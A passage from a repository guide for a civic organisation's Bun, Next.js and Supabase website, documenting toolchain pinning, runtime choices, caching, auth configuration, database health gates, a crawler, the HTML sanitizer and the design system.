right — `bun scripts/hooks/no-node-runtime.mjs --all` — while the guard
treated `--all` as a filename, read nothing, and exited 0. A flag that the
tool does not understand is not a failure; it is a path that does not exist,
and a guard that skips what it cannot read is a control that reports success
while measuring nothing. The same shape as `vercel pull` returning an empty
string for a `sensitive` variable, and as a `deploy` step that runs at all.

The tree walk also skips what is not this repository's runtime: the vendored
`.agents/skills/` and `agent/skills/` trees (pinned in `skills-lock.json` and
rewritten by `bunx skills update`), the gitignored `.kiro/` and `scratch/`
directories, and Markdown — because prose mentioning `npm install -g vercel` is
a sentence about the past, not a command. A guard that fires on prose teaches
people to reach for the bypass.

### Bun has a linter and a formatter now — and both were measured, and both were declined

Bun 1.4 ships `bun lint` and `bun fmt` as built-ins. Zero install, no
`node_modules` entry, no `#!/usr/bin/env node` shim. That is exactly the
shape of the "maximum Bun" claim, so it was measured against the two
devDependencies it would replace — **Biome** (lint + format) and **oxlint**
(React/hooks/Next.js rules) — rather than adopted on the strength of the
marketing.

**`bun lint` is oxlint.** It is the same engine: 96 rules run natively, and
`bun lint --doctor` says *"Using oxlint's defaults"* and *"Still needed:
oxlint (its defaults apply while package.json has it)"*. On a file with
known violations, the two produce **identical output** — same rule names,
same messages, same positions, same severities. `bun lint` is oxlint with the
package manager's copy removed.

**It was still declined, and the reason is the same one that pins `tsrs`.**
`oxlint` is pinned by `bun.lock`; `bun lint`'s rule set is whatever the
running Bun bundles, so its output changes only when the whole runtime pin
moves. A gate whose output can change without an install is a worse gate than
one whose version is a caret range in a lockfile — and the repo has already
reasoned this out for the type checker: *"it gates the type check, and it
moves fast — nine minor versions in nine days — so a caret range would let a
release change a gate's output under a routine `bun install`."* A
runtime-floated linter is the same hazard with a longer fuse. The pinned
`oxlint` stays.

**`bun fmt` is Prettier-compatible, and Biome's output is not.** With the
settings that map one-for-one onto `biome.json` — `printWidth = 100`,
`singleQuote`, `trailingComma = "es5"`, `semi`, `arrowParens = "always"`,
`bracketSpacing`, `jsxSingleQuote = false` — `bun fmt --check ./src` reports
**21 files** of 401 needing changes. That is a small diff, and the
differences are ordinary Prettier-vs-Biome ones.

**But one of those 21 files is `src/app/globals.css`, and there the
difference is a downgrade.** Bun's CSS formatter rewrites
`translate3d(var(--tw-enter-translate-x, 0), var(--tw-enter-translate-y, 0), 0)`
onto one line where Biome's keeps the arguments expanded, and it changes
`@import "tailwindcss"` to single quotes. `globals.css` is the design
system's source of truth — every `@theme` token, every `@utility` — and
reformatting it with a *less capable* CSS printer to save one devDependency
is a bad trade. Biome's formatter stays.

So the linter and formatter remain two devDependencies, both with
`#!/usr/bin/env node` shims. That cost is already paid down: every
invocation is `bun --bun <bin>`, so the shim runs on Bun and then execs the
native binary behind it.

`bun fmt` also offers `sortTailwindcss` — Tailwind class sorting — which
Biome does not. It is tempting, and it is **not** an addition: Biome would
not sort, so the two formatters would undo each other on every file, and a
class order that one tool asserts and the other rejects is a formatting
argument rather than a formatting rule. It becomes viable only if Biome's
formatter is replaced outright, and the CSS is what blocks that.

### Three runtimes, none of them Node

The claim "no Node.js anywhere" is true, and it is true for a reason that is
not obvious: **the deployed app runs on two runtimes, and neither is Node.**

| Surface | Runtime | Node.js? |
|---|---|---|
| Route handlers and ISR renders | Bun 1.4.5 (`bun --bun next start` in the Podman image) | no |
| Routing middleware (`middleware.ts`) | Edge — V8, no Node compatibility layer | no |
| Build, type check, unit tests, e2e, every script | Bun | no |

**The middleware is on the Edge runtime, and that is deliberate.** Next.js 16
deprecated the `middleware` file convention and renamed it to `proxy`, and the
rename is not housekeeping — it moves the code onto Node.js. Measured on this
repository, both ways, from the build output:

- `middleware.ts` compiles to the **Edge** runtime. The build manifest lists
  `server/edge/chunks/…` and the `edge-wrapper` template.
- `proxy.ts` compiles to a **Node** bundle — `server/middleware.js`, a
  CommonJS entry — and Next.js's own version history says why: *"Middleware is
  deprecated and renamed to Proxy. Proxy defaults to the Node.js runtime."*
  The build also rejects `export const runtime` inside a proxy file with
  *"Proxy always runs on Node.js runtime."*

So **the file convention decides the runtime**, and the current convention is
the one that keeps this project off Node.js. `middleware.ts` therefore stays,
with the reasoning recorded in the file's own docblock so a future
contributor does not "fix" the deprecation by reintroducing Node.

**Do not add `export const runtime` to `middleware.ts` either.** Next.js
accepts only `'edge'` and `'nodejs'`; `'nodejs'` would pin the auth gate to
Node, and unlike a build error, a runtime that differs between environments
fails at the first request rather than at the build.

**The Edge runtime is not Bun, and pretending otherwise would be its own
mistake.** It is V8 without the Node compatibility layer, which is why
`src/sentry.edge.config.ts` exists separately from `src/instrumentation.ts` —
the middleware's errors are reported by a different Sentry client because
they are raised in a different runtime. It also means the middleware cannot
use `node:` builtins, which is why `createServerClient` is the right call
there and a raw `pg`/socket client would not be.

### `npx` exists, and it is Bun

`bin/npx` in this repository is a shim that runs `bun x`. It is installed to
`~/.local/bin/npx` (which is on PATH here) and it exists because **Next.js
does not know about Bun.**

Next's package-manager detection (`get-pkg-manager.js`) checks for
`yarn.lock`, `pnpm-lock.yaml` and `package-lock.json`. A Bun project has none
of them, so it falls through to probing `yarn --version` and `pnpm --version`
and finally reports `npm` — and `get-npx-command.js` then returns the literal
`npx --yes`. On a machine with no Node.js that is a dead end:

```
$ bun x next@16.4.2 upgrade --agent latest
⨯ Could not prepare the upgrade: Executable not found in $PATH: "npx"
```

`npx <pkg> [args]` and `bun x <pkg> [args]` are the same operation, so the
shim maps one onto the other. That is what makes `next upgrade --agent`,
`next dev`'s agent hooks, and the `@next/codemod` runs work here at all.

Two flags are not the same and are handled explicitly: `--yes` is npm's
auto-confirm, which Bun has no equivalent for and never needs, so it is
dropped; and `--bun` is added, so a package cannot silently fall back to a
Node runtime that does not exist.

### The toolchain, CI and production run one pinned Bun

**The developer toolchain, CI and the self-hosted image all run the released
Bun `1.4.5`.** The developer pin is in `.mise.toml`:

```toml
[tools]
"npm:bun" = "1.4.5"
```

The CI pin is `BUN_VERSION: "1.4.5"`; the image uses `oven/bun:1.4.5`; and
`bun-types` is `1.4.5`. `scripts/check-bun-version.mjs` fails if any of those
drift apart or if a workflow reintroduces the mutable `canary` channel.

**The `npm:` backend is deliberate.** It publishes a real platform binary for
every supported target, so mise does not depend on the shape of Bun's GitHub
release assets. The exact version resolves through `oven-sh/setup-bun` to the
immutable `bun-v1.4.5` tag.

**This used to track the canary channel, and that was a gate defect.** During
one release upload, the `canary` archive returned 404 and two E2E shards
failed at `setup-bun` before running a test; a retry was the only way to a
green run. A canary also changes without a commit. A released version is
immutable, so a rerun tests the same runtime and a failure names the commit.

**Production is the same release, not a channel.** The app is served from the
self-hosted Podman image, which builds and runs `1.4.5` from the `Containerfile`:

| Where | Bun | Why |
|---|---|---|
| Developer machine | `1.4.5` | `.mise.toml`; the same runtime the lockfile was resolved with |
| CI | `1.4.5` | `BUN_VERSION`; exact release, not a channel |
| Production (self-hosted Podman) | `1.4.5` | `Containerfile` build and runtime stages; the serving path |

There is no hosted runtime with its own patch selection any more — the Vercel
deployment and its `vercel-deploy` job were removed on 2026-12-07 — so nothing
can diverge from the pin. `bun.lock` pins the dependency graph in every case.

### The project is typed against Bun, not against Node

`tsconfig.json` carries an explicit `types` allowlist — `bun-types`, `node`,
`react`, `react-dom` — so the global type surface is a decision rather than
whatever happens to be in `node_modules/@types`. `bun-types` is Bun's own type
package; it is what makes `Bun.file`, `Bun.spawn` and the `bun:*` modules
type-checked here.

**The `typescript` package is backed exclusively by `tsrs`**, the native
Rust compiler port of TypeScript 7 (Cloudflare + VoidZero). It is provided
via `tools/typescript-shim/`, which Next.js resolves under
`experimental.useTypeScriptCli` (see "The `typescript` package is a shim").
Both the build's internal type check and the project's `bun run typecheck`
gate run the identical native `tsrs` compiler binary, with zero JavaScript
runtime overhead and zero Node.js.

**`@types/node` is still present, and it cannot be removed.** `bun-types`
*extends* Node's compatibility layer rather than replacing it — its
`index.d.ts` opens with `/// <reference types="node" />` and the package
depends on `@types/node` outright — and Next's own `next/types/global.d.ts`
carries the same reference. The `node:` builtin module declarations the
scripts import (`node:fs`, `node:child_process`) come from there too. So
"remove Node" means the *runtime* and the *toolchain*, which is done; the
*type declarations* are a compatibility surface Bun itself depends on.

**One consequence is load-bearing, and it is a test-shaped one.** Bun's
`fetch` is the Fetch API plus a `preconnect` member, so `globalThis.fetch` is
not the DOM's `fetch` and a `vi.fn()` is not assignable to it. Rather than
cast thirty-four times across six suites, there is one helper:
[`src/lib/__tests__/fetch-mock.ts`](./src/lib/__tests__/fetch-mock.ts). It
*completes* a mock — adding `preconnect` as a no-op — so the object genuinely
is a `typeof fetch`, and it holds the repository's only fetch-mock cast, in
one documented place. A new suite that stubs `fetch` uses `installFetchMock`
rather than reaching for the global directly.

### App Router structure
- **Server Components** handle all data fetching via `createClient` from `@supabase/ssr`.
- **Client Components** are scoped to interactive leaves: Cart, Wishlist, command palette, Stripe checkout.
- Dynamic pages use `[slug]` routing; `generateMetadata` is mandatory on every dynamic route.
- `cacheLife` profiles are set to `"hours"` across all catalog and content fetches — do not change to `"minutes"` without re-measuring (see Conservation Mode below).
- **The `/products` sidebar categories query is cached, and that is the end of it.** An uncached inline fetch here used to log a prerender warning on every build; `0e65c6a` lifted it out of the page into `getCategories()` with `'use cache'`, `cacheLife('hours')` and `cacheTag('categories')`, and a clean build is now silent. A follow-up once asked for it to move inside a Suspense boundary, and that half is moot: `/products` sets `export const instant = false` — a deliberate Block opt-out, because per-category SEO titles require awaiting `searchParams` in `generateMetadata` — so there is no prerender pass to warn about, and the segment's boundary is `src/app/products/loading.tsx`, which already covers the whole page. Adding a second boundary would trade a warning that no longer exists for a flash of an empty sidebar. Re-verified 2026-09-30 with `rm -rf .next && NEXT_E2E_BUILD=true NEXT_SKIP_ENV_VALIDATION=1 bun run build`: `/products` prerenders as `◐`, build silent.

**A `cacheTag` is a contract with a writer in another file.** `'use cache'` plus
`cacheTag('faqs')` caches the read; `revalidateTag`/`updateTag` expires it. A
`revalidatePath` is not a substitute — it refreshes that route, while any other
page reading the same cached function keeps the old value. `/api/faqs` and
`/api/partners` shipped with a write and no invalidation at all, so an admin
edit stayed invisible for the `hours` profile's lifetime; the read and the
write were each correct in isolation, which is why review did not see it.

`scripts/check-cache-tag-wiring.mjs` (CI step "Cache tag wiring") fails when a
produced tag has no invalidator, when an invalidator names no producer, and
when an exemption in `TIME_ONLY_TAGS` outlives the tag it excused. A tag whose
freshness is genuinely time-based needs an entry there **with a reason** — the
list is a ratchet, not a mute button.

### Site identity — one source of truth
**`src/config/site.ts` owns "where does this site live".** `metadataBase`, every
canonical URL, every `og:url`, `sitemap.xml`, `robots.txt`, and all JSON-LD
`@id`/`url` values derive from `env.NEXT_PUBLIC_SITE_URL`. Nothing may hardcode
`indivisiblefairoaks.org` for those purposes.

- Build page metadata through `pageMetadata()` in `src/lib/metadata.ts`. It
  guarantees a canonical, an `og:url`, a Twitter card and a robots directive.
  Returning a hand-written `Metadata` literal is how the `og:url` bug happened.
- **Next replaces, never merges, `openGraph`.** A child that declares its own
  `openGraph` discards the parent's — including `images` from the
  `opengraph-image` file convention. This is why `pageMetadata` sets an explicit
  default card.
- `IS_PRODUCTION_SITE` is true only when the configured origin is the apex.
  Otherwise the whole build emits `noindex, nofollow` and `robots.txt` returns
  `Disallow: /`, so previews and staging can never compete with the apex.
- **The apex cutover is therefore a single env change**, not a code sweep. See
  `docs/apex-cutover-runbook.md`.
- `app/page.tsx` shares its segment with the root layout, and Next does not
  apply a segment's own `title.template` to itself — the homepage must pass an
  absolute title.
- **The news feed is one document built from the news and bulletin reads, not a
  second content type.** `/news/feed.xml` (RSS 2.0) and `/news/feed.json` (JSON
  Feed 1.1) are built by `src/lib/news-feed.ts` from the same cached
  `getPublishedPosts()` and `getNewsletters()` calls that render `/news` and
  `/newsletters`, so publishing or editing a post or bulletin updates both
  documents with no second write. A new syndicated content type belongs in
  `buildNewsFeedItems`, not in a third feed route.

### Navigation and legacy URLs
- `src/config/routes.ts` is the single source of truth for primary navigation.
  `Header.tsx` renders the desktop row and the drawer from it, and
  `isActiveRoute()` supplies `aria-current`. Add a link there, not inline.
- **The horizontal nav row is `2xl` and above only.** The nine labels at
  `tracking-[0.2em]` render a ~1047px row, which needs ~1700px of viewport with
  the logo and action cluster. That fits no standard breakpoint at full label
  length, which is why `NavLink.short` exists: the desktop row uses the short
  label, the drawer uses the full one. Do not drop `short` — without it the row
  silently reverts to ~1700px and overflows.
- `e2e/header-fit.spec.ts` asserts the header fits at eight widths from 320px to
  1920px and that the account entry is reachable at every one. It exists because
  this has already broken twice, and the symptom (a Playwright click timeout) did
  not identify the cause.
- `src/config/legacy-redirects.ts` maps the old Google Sites paths to their real
  equivalents as permanent redirects. It is imported by **both** `next.config.ts`
  (which cannot resolve the `@/` alias, hence the standalone module) and
  `getAllPublishedSlugs()`, so a shadowed CMS slug is never prerendered. The two
  cannot drift.

### Supabase backend
- PostgreSQL with RLS on every user-facing table. Anon key = read-only + insert on allowlisted tables only.
- Auth includes MFA support. Middleware enforces session checks on `/account`, `/admin`, `/login` **only** — do not expand middleware scope without checking Fluid CPU budget.
- Edge Functions: `notify-contact`, `checkout`, `search`, `webhook`, `health`,
  `wall-e-chat`, `walle-refresh`, `crm-broadcast-send`, `data-points`,
  `sync-mobilize-events`. All are deployed by
  `.github/workflows/supabase.yml`; `crm-broadcast-send` joined that list only
  recently, and until it did, `CRM_BROADCAST_FUNCTION_URL` pointed production at
  a route no pipeline shipped. Invoked directly from Server Actions; never call
  Edge Functions from Client Components.
  **JWT verification is on unless a step says `--no-verify-jwt`.** Five functions
  are deliberately public (`notify-contact`, `search`, `webhook`, `health`, `data-points`);
  `checkout`, `wall-e-chat`, `walle-refresh`, `crm-broadcast-send` and
  `sync-mobilize-events` require a
  key. A step that silently loses the flag turns a credentialed endpoint into a
  public one; one that silently gains it makes an internal endpoint unreachable.
  The `verify` job probes each function and asserts the specific expected code —
  400, 400|401, 405, 401 for `crm-broadcast-send` and `sync-mobilize-events`, or
  200 for `health` and `data-points` — so neither direction passes
  silently. **A config var and a deploy step have to land together.**
- **The Mobilize sync is the one place the service key lives in Postgres.**
  `sync-mobilize-events` is scheduled by `pg_cron` → `pg_net`, and the job reads
  its URL and key from **Vault at run time** rather than embedding them in
  `cron.job.command`. This is the case `secrets.manifest.mjs` anticipated when it
  recorded Vault as unused "because every consumer is an edge function … worth
  revisiting if a server-side consumer ever needed a secret". The scope — org,
  radius, city allowlist, virtual — is data in `mobilize_settings`, editable from
  `/admin/events → Mobilize`, not code. See
  [`docs/mobilize-sync.md`](./docs/mobilize-sync.md).
- `supabase/config.toml` governs the **local** CLI stack only. The hosted
  project's `site_url` / `additional_redirect_urls` live in the dashboard —
  Authentication → URL Configuration. Magic links and OAuth callbacks fail
  closed against that list, so an apex cutover that misses it strands every user.
- **The hosted Site URL and redirect allow-list drifted to an unrelated domain,
  and nothing in the repository could see it.** Both read
  `https://ai.foodshare.club` while the app served
  `https://test.indivisiblefairoaks.org`, so every magic link went to a host with
  broken TLS *and* this project's own callback was rejected, because the
  allow-list named only the wrong host. Login was broken end to end with no
  failing test, build or review — the state lives in a dashboard. Fixed by
  `PATCH /v1/projects/<ref>/config/auth`, and `scripts/check-auth-redirects.mjs`
  now reconciles both settings nightly from `secret-audit.yml`, with an offline
  pre-commit half proving no absolute `/auth/callback` URL returns to source.
  The login page builds its callback through `authCallbackUrl`: it uses
  `window.location.origin` on a real host and `NEXT_PUBLIC_SITE_URL` when the
  page is at a wildcard bind address. The hosted settings are still a place the
  origin can go wrong, but the app no longer copies a wildcard host into the
  email.
- **The redirect allow-list is comma-separated, and getting that wrong fails
  silently.** `GOTRUE_URI_ALLOW_LIST` is documented as "a comma separated list of
  URIs" and GoTrue's config field is a `[]string` populated by go-envconfig,
  which splits slices on commas. Newlines are **not** a separator: the Management
  API strips them from a multi-line value before storing, collapsing three URLs
  into one entry that matches nothing. `uri_allow_list` must also be a string —
  an array is a `400`. So the correct write is one comma-separated string, and
  this project carries all three hosts that way:
  `site_url` is the origin the deployment serves, and the allow-list is the
  staging, apex and `www` callbacks. `scripts/check-auth-redirects.mjs` parses on
  commas for the same reason and reports a concatenated value as drift,
  because the corrupted result *looks* configured while rejecting every
  callback — strictly worse than an obviously empty list.
- **`otp_disabled` is not evidence that auth email is off.** Auth email *is*
  configured (`smtp.resend.com:465`, user `resend`, sender and admin address
  set) and the mailer path authenticates — a live `AUTH LOGIN` against the relay
  returns 235. GoTrue answers `otp_disabled` for an address that has no account,
  because confirming it either way would enumerate users, so a probe using a
  synthetic address "proves" nothing either way. An earlier revision of this file
  asserted the opposite on exactly that evidence; it takes a real account to
  test, and a guess here becomes a false statement in an authoritative document.
  `/authorize` is the probe that does carry meaning: every provider reports
  unsupported or disabled, so `signInWithOAuth` cannot complete until one is
  configured. `signInWithOtp` and `resetPasswordForEmail` have a working mailer
  behind them and are limited by whether the address has an account.
- **RLS role-repair pattern**: after project restore/re-provisioning, policy→role OID references can orphan (`pg_policies` shows `{public}` but matches nobody). Playbook: `DROP POLICY … ; CREATE POLICY … TO authenticated …`. There is no dedicated migration for this — the pattern responds to a re-provisioning event rather than a schema change, so it lives in   `scripts/rls-role-repair.mjs` and not in `migrations/`.

- **The health read is memoized for 20 seconds and the operational logs are
  pruned.** `/api/health` reads `ice_crawl_health`, whose seven scalar subqueries
  scan `ice_crawl_ticks` and `ice_scan_runs`. An uptime monitor can poll the
  anchor far faster than the five-to-fifteen-minute cron can change the answer,
  so the view's result is memoized per isolate for 20 seconds
  (`src/lib/ttl-cache.ts`) while the database probe stays live — measured at a
  **173 ms median** per view read before the change. The memo takes effect on
  the deployed build; `pg_stat_statements` still shows the unmemoized path while
  production serves the pre-change commit. Two indexes serve the
  subqueries directly, and `prune-ice-operational-logs` bounds the tables the
  view scans (30 days of scan runs, 90 of crawl ticks, 7 of pg_cron history).
  The daily `check-schema-hygiene.mjs` run owns both halves: it fails if the
  retention job is missing, inactive, failing, not running, or succeeding
  without the history actually shrinking — the effect, not the schedule. It
  also fails when an active job that has run before has not succeeded inside two
  of its own schedule periods plus a quarter of an hour: that comparison is the
  only way a daily job can be caught at all, because a fixed fifteen-minute
  window reads the same `0/15m` for a healthy daily job and a dead one. The four
  schedules the migrations install are an expected set, so one dropped by a
  restore or a dashboard edit is a finding rather than an absent row; the ICE
  five stay with the watchdog, which already fails on a missing one. A schedule
  whose window is longer than the seven days of history the retention job keeps
  is reported as not judged, never passed: the evidence is pruned before the
  answer is knowable. And it
  fails if any statement over a `public` table touches 8,000+ blocks (about 64 MB) per
  call across 100+ calls, or dirties ~500 MB, spills ~50 MB to temp files, or
  writes ~500 MB of WAL per day — the numbers the Disk IO budget is actually
  spent in. Hits count: a cached sequential scan is CPU and latency even when it
  never touches disk. The `public` filter is measured, not stylistic:
  PostgREST's own type lookup costs ~7,900 blocks per call and Postgres's
  `information_schema.columns` ~6,500, and neither is a property of this schema.
  Rates divide by the `pg_stat_statements` window, so the gate can return to
  green. A missing `pg_stat_statements` is reported as SKIPPED, never as clean,
  and a clean run prints the worst three statements plus whether `track_wal` is
  on — a silent green never says whether the budget is being spent. Two further
  measurements report the *drivers* rather than a verdict: cron runs per job over
  fifteen minutes, and `pg_stat_user_tables` writes worst-first (cumulative
  since the statistics reset, so two runs give the rate).

  Measured on 2026-12-05, the recurring writers were `ice_crawl_pages` (55,403
  updates, ~583/day, over 370 live rows — the crawl's per-page state, not
  reducible without changing crawl semantics), `ice_crawl_discoveries` (8,125
  updates) and `ice_source_reports` (7,776 updates). The avoidable one was the
  cron: `deliver-admin-audit-outbox` ran 15 times per 15 minutes — 1,440
  transactions a day against an outbox holding **zero rows**. It now runs every
  five minutes (288/day, `20261205140000`): the queued row is already durable in
  `admin_audit_outbox`, so five minutes adds no delivery bound a person can
  observe, and the function's backoff is unchanged. Its Vault credential is
  seeded by the Supabase workflow after the function deploy; before that step
  existed the job fired every thirty minutes and posted nothing, which is why
  `mobilize_sync_runs` has no rows between 2026-11-23 and the day this was
  found. The first cron-driven run after the seed (2026-12-05T12:00:05Z) wrote
  `updated: 0, hidden: 0` over four checked events, so the skip is exercised on
  the path that runs it forty-eight times a day. The Mobilize sync rewrote
  every mapped row each run (measured: 2 updates and 2 re-hides on a seven-row
  table); it now writes only when a fact changed, and never re-hides a row that
  is already hidden. `last_synced_at` therefore records the last write, not the
  last sighting, and no reader depends on the difference.

### ICE source crawl and evidence images
- **The approved-source crawler is separate from surge alerts.** It reads
  enabled rows in `ice_crawl_sources`, stores reports in `ice_source_reports`,
  records page provenance in `ice_crawl_pages`, and uses `ice_crawl_frontier` as
  its resumable queue. Nationwide discovery queues candidates for admin
  confirmation; it does not publish an unapproved source. Surges are computed
  from the community feed only (`docs/ice-alert-notifications.md`).
- **A scheduled tick has 35 seconds inside a 60-second function.**
  `MAX_TICK_PAGES = 400` is a runaway guard, not a target. Do not raise the 12-page DOJ window to
  reach older releases; that is what the cursor is for. The `*/10` cron asks for
  `mode=sources&limit=2` and rotates by `last_crawled_at`.
- **The DOJ API is department-wide and relevance-filtered at extraction.**
  `https://www.justice.gov/api/v1/press_releases.json?sort_by=created&sort_order=DESC`
  is the only un-challenged entry point; the HTML pages and sitemap sit behind
  Akamai. The filter matches title and teaser only, never body text. No terms
  means no reports, not the unfiltered feed.
- **The DOJ cursor is one URL in `ice_crawl_frontier`.** A drained 12-page
  window saves `highest parsed page + 1`; the next tick expands a lone page at
  or beyond 12 into the next 12-page window. At the API end no cursor is saved
  and the following tick re-seeds the newest window. Do not add a numeric cursor
  column or a second queue. The cursor is a high-water mark, not a gap-repair
  ledger, and backfill ticks do not re-fetch the newest window until the walk
  ends.
- **Evidence images live in the private `ice-evidence` bucket.** Current paths
  are `<source_id>/<dedupe_key>.webp`; pre-fix paths have a `<page_id>/`
  segment. A pre-fix object is not an orphan just because current code would not
  create that shape — only an object with no exact
  `ice_crawl_page_images.storage_path` row is. Delete exact paths through the
  Storage API, never a folder or `storage.objects` directly, and re-query the
  candidate paths immediately before deletion.

  Full runbook, SQL audit, and the 2026-11-26 cleanup record:
  [`docs/ice-source-crawl.md`](./docs/ice-source-crawl.md).

### Commerce
- **There is no online checkout: the storefront is a catalog.** The legacy cart,
  the Stripe checkout route, the Stripe webhook, the `checkout`/`webhook` edge
  functions, the admin order surfaces, the coupon admin and the Stripe scripts
  were removed in one change. A half-removed checkout is worse than either
  state, because the cart button and the "Buy" affordance still imply a
  purchase path that does not exist. The product page's primary action is an
  enquiry link into `/contact`, and the wishlist saves items without a cart
  hand-off.
- `src/config/commerce.ts` owns currency, shipping rates and price formatting.
  The Product JSON-LD, `/shipping-returns` and the admin product surfaces read
  from it — the checkout no longer does. The site previously charged `nzd` with
  Auckland pickup addresses while its structured data advertised `USD`; do not
  reintroduce a per-site currency literal. Shipping rates are placeholders
  pending the chapter's confirmation.
  `commerce-no-nzd.test.ts` fails the build on any `nzd` residue in those
  surfaces.
- **The order tables remain in the database and nothing reads them.** Removing
  the application layer did not drop `orders`, `order_items` or `coupons`; the
  history is left intact rather than destroyed. A future provider writes into
  the same tables — migration `20261009000000` added `source`/`external_id`
  with the `orders_source_check` constraint, and a new provider adds a mapper
  plus a CHECK value in the same change, never a second orders table. Reads do
  not select those columns until the migration is pushed: PostgREST refuses a
  select naming an unknown column.
- **Do not reintroduce a checkout route without the rest of the stack.** The
  removed pieces were coupled: the cart store, `buildCheckoutItems()`, the
  Stripe session route, the webhook that wrote order rows, and the admin order
  surfaces that made those rows visible. Rebuilding one of them in isolation is
  how this storefront shipped `nzd` sessions beside `USD` structured data.

### Sanitization layer
`sanitizeWPContent` in `src/lib/` must wrap **all** HTML from the `content` table before render. It:
1. Strips Google Sites page furniture — see below.
2. Removes legacy WPForms shortcodes (replaces with native contact component).
3. Strips spam keywords (Casino, Slot, Betting, etc.) and their parent elements.
4. Drops outbound links not matching trusted domains (supabase.co, stripe.com, indivisiblefairoaks.org).

Never render raw Supabase HTML without this helper — treat it as a security boundary.

**Spam keywords match on word boundaries, not substrings.** All three call sites
— `isSpamContent`, the element-removal pass, and the contact form — go through
`containsSpamKeyword()`, which builds `\b<keyword>(?:s|es|ed|ing)?\b`. This is
load-bearing in both directions. The inflection allowance is why `isSpamContent(
'hot slots action')` is still spam. The boundaries are why a paragraph about a
**judicial** review or **pragmatically** better canvassing survives: matching
`'judi'` as a substring deleted the entire `<p>`, `<div>` or `<a>` that mentioned
it, and the contact form told the resident they were a spammer. The list is
still aggressive on purpose — a bare `slot`, `bonus` or `bingo` *is* still a hit,
which is documented in `sanitize-keywords.test.ts` rather than left as a
surprise. Adding a fourth matcher here re-opens the same bug; export and use
`containsSpamKeyword` instead.

**The block editor must produce markup the sanitizer preserves.** A property
test asserts `sanitize(serialize(blocks)) === serialize(blocks)` for arbitrary
blocks. It is the only thing standing between a newly added block type and
silently vanishing on publish — it is how a `button` block was caught being
deleted. The one documented exemption is content that is genuinely spam, since
deleting that is the filter working. A failure here is a sanitizer bug or a
missing block type, not a flaky test.

**The sanitizer's allowlist is therefore load-bearing, and the test that says so
must keep saying it.** An image's measured `width` / `height` reach the reader
only because `img: ['src', 'alt', 'width', 'height', 'loading']` permits them.
The properties were present in the model and the serializer from the start and
populated by nothing; the moment the uploader began filling them in, the
allowlist became a correctness dependency rather than a tidy list. Narrowing it
now fails the round-trip test at the boundary instead of as a slow, invisible
regression in the field.

**Container tags are dropped with their bodies, and the option that sounds like
it does this does not.** `disallowedTagsMode: 'discard'` strips a tag and keeps
its children — right for inline markup, wrong for a container. A migrated page's
`<form>` or `<marquee>` re-injected its contents as live body copy, and
`htmlToExcerpt` runs the same sanitizer, so that copy also reached the SERP meta
description. Two options look like the fix and are neither:

- **`nonTextTags`** sets sanitize-html's `skipText`, which suppresses the *raw
  text* directly inside a disallowed tag. A container's children are elements, so
  `<marquee><p>x</p></marquee>` still emitted the `<p>`. It is correct for
  `script` / `style` / `textarea` / `option` and nothing more.
- **`exclusiveFilter`** is never consulted for a tag that is *already disallowed* —
  sanitize-html returns from its close handler before reaching it. Returning true
  for `form` there does nothing at all.

**`sanitize-html` is pinned at `>= 2.18.0`, and the reason is this file's own
mechanism.** GHSA-x3q4-9hxx-gx8m: a `discard` region's end was decided by
htmlparser2's *implicit* close, while a browser ends a raw-text element at the
literal `</noscript`. An end tag for an ancestor could therefore make
htmlparser2 close the element early, and the content after that point was
rendered rather than discarded. The fix keeps discarding until the offset the
browser would have used, and the upstream source names the advisory.

That is not a hypothetical for this file: `disallowedTagsMode: 'discard'` and
`nonTextTags` are exactly the two options the advisory is about, and
`htmlToExcerpt` runs the same sanitizer — so a discarded region's early end
would have reached the SERP meta description as well as the page.
`bun run audit:deps` is what caught it; the baseline entry it would have
needed is not there, because the fix was a version bump rather than an
accepted risk.

The removal is a **pre-pass**, and its position is the part that is invisible
until it bites. The pass that strips active-content tags already removes the
opening and closing tags of `form`, `object`, `select` and `marquee`, destroying
the evidence: afterwards there is no `<marquee>` left to match, so a subtree
removal placed after it silently matches nothing. Both wrong fixes were applied
and observed to change nothing before the ordering was found.
`sanitize-hardening.test.ts` pins every member of `MIGRATED_PAGE_FURNITURE` and
the ordering. The unclosed-tag sweep runs to the end of the input, so it is
applied **only** to the four tags whose truncated variants the migration actually
left behind; extending it to `<form>` would delete the rest of a valid page.

**The CMS bodies are plain text, not HTML.** The Google Sites export stripped
every tag, so the site chrome arrived as literal lines — "Search this site",
"Skip to main content", a sidebar navigation repeated three or four times, and a
trailing "Report abuse / Page details / Page updated" block. Tag-based filtering
cannot see any of it. `stripMigratedSiteChrome()` handles it, gated on
`looksLikeGoogleSitesExport()` so it can never touch hand-authored content.

Derive meta descriptions with `htmlToExcerpt()`, never by slicing the raw body.
Slicing raw text is how shipped SERP snippets came to begin "IndivisibleFairOaks.org
- Links Search this site Embedded Files…".

---

## Design System — "Civic Broadsheet"

The public site is a printed civic broadsheet: warm paper, ink, cobalt, signal
red and brass. Fraunces carries display type; Inter carries reading and UI.
The palette is defined in `src/app/globals.css`; sharp-corner, rule-first
patterns and public-page primitives live in `src/app/editorial.css`.

### Public page primitives

- Wrap every public page root in `civic-page`. It is the guardrail that keeps
  legacy soft cards, drop shadows, and all-caps black headings from returning.
- Use `.civic-section`, `.civic-section-head`, `.civic-section-index`,
  `.civic-section-title`, `.civic-lede`, `.civic-panel`, `.civic-meta`,
  `.civic-link-arrow`, and `.civic-prose` before inventing
  another one-off recipe.
- `PageMasthead` is the shared opening for every public route. Do not add a
  second hero grammar or a per-page atmospheric shader.
- The shared action primitive is `src/components/ui/Button.tsx`. Use
  `primary`, `signal`, `outline`, or `ghost`, and keep the minimum touch target
  at 44px. Brass (`signal`) is for action, not body text.

### Palette and contrast

Light: `--background #f4efe4`, `--foreground #142033`, `--primary #1d4ed8`,
`--accent #b42318`, `--accent-gold #e0a82e`, `--surface-card #fbf8f0`,
`--surface-muted #ebe4d5`, `--border #cfc4b1`.

Dark: `--background #101522`, `--foreground #f2ecdf`, `--primary #335ce8`,
`--accent #ff8a73`, `--accent-gold #f3c15b`, `--surface-card #1b2435`,
`--surface-muted #171e2d`, `--border #3a4559`.

`--accent` and `--accent-gold` are surfaces and borders on light pages, never
body or heading text. On dark surfaces use `--accent-gold-on-dark` for gold
text, `--primary-on-dark` for blue display text, and the `--ink-*-on-dark`
pair for body and secondary copy. The axe gate enforces the result; re-measure
rather than swapping a token blindly.

### Type, radius, elevation, motion

- Display: Fraunces Variable, weight 600 for public headings. Reading/UI:
  Inter Variable. Do not introduce a third public family. Retire Outfit from
  public components and CMS block styles.
- Uppercase is for kickers, labels, buttons, and stamps only. Long headings are
  sentence case, never `font-black uppercase`.
